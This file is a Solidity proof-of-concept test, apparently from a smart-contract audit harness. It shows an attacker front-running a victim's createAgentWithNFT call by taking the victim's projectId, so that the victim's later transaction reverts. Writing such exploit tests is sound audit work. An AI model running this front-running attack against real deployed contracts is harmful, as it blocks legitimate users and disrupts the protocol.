// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_594_L09_r2 is ExhibitHarness {
    function exploit() internal override {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xA11CE);
        nft.mint(victim, 1);
        nft.mint(victim, 2);
        nft.mint(attacker, 3);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);

        bytes32 p1 = keccak256("p1");
        bytes32 p2 = keccak256("p2");

        // Before: victim legitimately creates an agent with NFT tokenId 1
        vm.prank(victim);
        bool okBefore = _probe("createAgentWithNFT", address(blueprint), _agentData(p1, "prop1", "url1", 1));
        assertTrue(okBefore, "before probe failed");

        // Attacker front-runs victim's pending createAgentWithNFT(p2, tokenId 2)
        // by consuming projectId p2 with their own NFT tokenId 3
        vm.prank(attacker);
        blueprint.createAgentWithNFT(p2, "prop2", address(0), "url2", 3);

        // After: victim's fresh legitimate operation with p2 now reverts
        vm.prank(victim);
        bool okAfter = _probe("createAgentWithNFT", address(blueprint), _agentData(p2, "prop2", "url2", 2));
        assertFalse(okAfter, "after probe succeeded (no DoS)");
    }

    function _agentData(bytes32 projectId, string memory prop, string memory url, uint256 tokenId)
        private
        pure
        returns (bytes memory)
    {
        return abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            projectId,
            prop,
            address(0),
            url,
            tokenId
        );
    }
}
